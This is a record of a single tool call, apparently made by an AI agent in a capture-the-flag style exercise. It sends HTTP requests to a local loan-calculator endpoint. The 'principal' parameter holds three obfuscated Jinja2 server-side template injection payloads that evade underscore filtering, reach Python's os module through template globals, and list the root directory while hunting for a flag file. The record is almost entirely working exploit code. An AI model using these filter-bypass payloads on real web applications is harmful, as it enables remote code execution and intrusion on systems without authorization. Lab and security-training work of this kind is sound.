# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg"},"max-requests":3,"query":{"payment":"100","principal":"{{params::row(v1)}}","term":"60","u":"_"},"url":"http://127.0.0.1:32859/total_loan_payments","variables":{"v1":["{%set a=request|attr('args')|attr('get')('u')%}{%set g=cycler|attr(a~a~'init'~a~a)|attr(a~a~'global'~'s'~a~a)%}{%print(g|attr(a~a~'getit'~'em'~a~a)('os')|attr('listdir')('/')|count('f')+'x'|length|int)%}","{%set a=request|attr('args')|attr('get')('u')%}{%set g=cycler|attr(a~a~'init'~a~a)|attr(a~a~'global'~'s'~a~a)%}{%print(g|attr(a~a~'getit'~'em'~a~a)('os')|attr('listdir')('/')|select('in','flag')|length)%}","{%set a=request|attr('args')|attr('get')('u')%}{%set g=cycler|attr(a~a~'init'~a~a)|attr(a~a~'global'~'s'~a~a)%}{%print(g|attr(a~a~'getit'~'em'~a~a)('os')|attr('listdir')('/')|join('')|length)%}"]}},"identifier":"ssti_listdir_flag_search"}
```

